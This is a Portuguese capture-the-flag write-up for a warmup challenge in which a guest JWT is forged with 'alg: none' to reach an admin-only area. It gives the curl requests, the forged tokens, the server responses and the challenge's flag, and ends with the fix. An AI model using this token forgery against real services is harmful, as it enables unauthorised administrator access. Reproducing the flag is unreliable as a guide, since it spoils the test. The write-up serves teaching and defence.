# Bilhete Falso

## Informacoes do desafio

- Categoria: Warmup
- Evento: CTF - Programa de Estagio 2026
- Pontuacao: 100 pts
- Link: http://98.94.69.132:32449/

## Enunciado

A bilheteria VIP da um "ingresso" (JWT) para cada visitante. Voce so tem credenciais de `guest`, e a area VIP exige `admin`. Mas o seguranca que confere os bilhetes tem um pessimo habito: ele confia no que voce escreveu no bilhete. Forje o seu.

O formato esperado da flag e:

```text
donotecho{flag}
```

## Reconhecimento

Ao acessar a raiz da aplicacao, o servidor informou as rotas principais:

```bash
curl -i http://98.94.69.132:32449/
```

Resposta:

```text
Bilheteria VIP
POST /login  {"user":"guest","pass":"guest"}  -> pega seu token
GET  /vip    Authorization: Bearer <token>          -> area VIP (so admin)
```

Primeiro, foi feita uma tentativa de acessar a area VIP sem token:

```bash
curl -i http://98.94.69.132:32449/vip
```

Resposta:

```json
{"error":"token ausente"}
```

## Obtendo o JWT de guest

Usando as credenciais indicadas pelo proprio desafio:

```bash
curl -i -X POST http://98.94.69.132:32449/login \
  -H 'Content-Type: application/json' \
  -d '{"user":"guest","pass":"guest"}'
```

Resposta:

```json
{
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJyb2xlIjoiZ3Vlc3QiLCJ1c2VyIjoiZ3Vlc3QiLCJpYXQiOjE3ODM2ODU2ODh9.1EOkzqKckJBALOC7mftBxsI-XRwcosYWbjB1NSawrlc"
}
```

O JWT possui tres partes:

```text
header.payload.signature
```

Decodificando o header:

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

Decodificando o payload:

```json
{
  "role": "guest",
  "user": "guest",
  "iat": 1783685688
}
```

O campo importante e `role`, pois a area VIP exige `admin`.

## Teste com payload alterado

Foi feita uma primeira tentativa alterando apenas o payload de `guest` para `admin`, mas mantendo o header `HS256` e a assinatura antiga:

```text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJyb2xlIjoiYWRtaW4iLCJ1c2VyIjoiZ3Vlc3QiLCJpYXQiOjE3ODM2ODU2ODh9.1EOkzqKckJBALOC7mftBxsI-XRwcosYWbjB1NSawrlc
```

Requisicao:

```bash
curl -i http://98.94.69.132:32449/vip \
  -H 'Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJyb2xlIjoiYWRtaW4iLCJ1c2VyIjoiZ3Vlc3QiLCJpYXQiOjE3ODM2ODU2ODh9.1EOkzqKckJBALOC7mftBxsI-XRwcosYWbjB1NSawrlc'
```

Resposta:

```json
{"error":"token invalido: invalid signature"}
```

Isso confirmou que, quando o algoritmo e `HS256`, a assinatura ainda e validada.

## Exploracao com alg none

O enunciado dizia que o servidor confiava no que estava escrito no bilhete. Em JWTs vulneraveis, isso normalmente indica ataque com `alg: none`, em que o token declara que nao usa assinatura.

Foi criado um novo header:

```json
{
  "alg": "none",
  "typ": "JWT"
}
```

E um payload com permissao de admin:

```json
{
  "role": "admin",
  "user": "guest",
  "iat": 1783685688
}
```

O token forjado ficou assim:

```text
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJyb2xlIjoiYWRtaW4iLCJ1c2VyIjoiZ3Vlc3QiLCJpYXQiOjE3ODM2ODU2ODh9.
```

O ponto final no fim e importante: ele representa o terceiro segmento do JWT, ou seja, uma assinatura vazia.

Tambem foi testado o token sem esse terceiro segmento:

```text
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJyb2xlIjoiYWRtaW4iLCJ1c2VyIjoiZ3Vlc3QiLCJpYXQiOjE3ODM2ODU2ODh9
```

Resposta:

```json
{"error":"token invalido: jwt malformed"}
```

Ou seja, a aplicacao ainda exigia o formato com tres partes.

## Acesso a area VIP

Com o token `alg: none` e assinatura vazia:

```bash
curl -i http://98.94.69.132:32449/vip \
  -H 'Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJyb2xlIjoiYWRtaW4iLCJ1c2VyIjoiZ3Vlc3QiLCJpYXQiOjE3ODM2ODU2ODh9.'
```

Resposta:

```json
{
  "message": "Bem-vindo, admin!",
  "flag": "donotecho{4lg_n0n3_str1k3s_4g41n}"
}
```

## Flag

```text
donotecho{4lg_n0n3_str1k3s_4g41n}
```

## Conclusao

A vulnerabilidade estava na aceitacao de JWT com `alg: none`. Como o backend confiava no algoritmo informado pelo proprio token, foi possivel trocar o papel de `guest` para `admin` e enviar um JWT sem assinatura valida.

Para corrigir esse tipo de falha, o servidor deve definir explicitamente quais algoritmos aceita durante a verificacao, por exemplo apenas `HS256` ou `RS256`, e nunca aceitar `none` em tokens vindos do usuario.
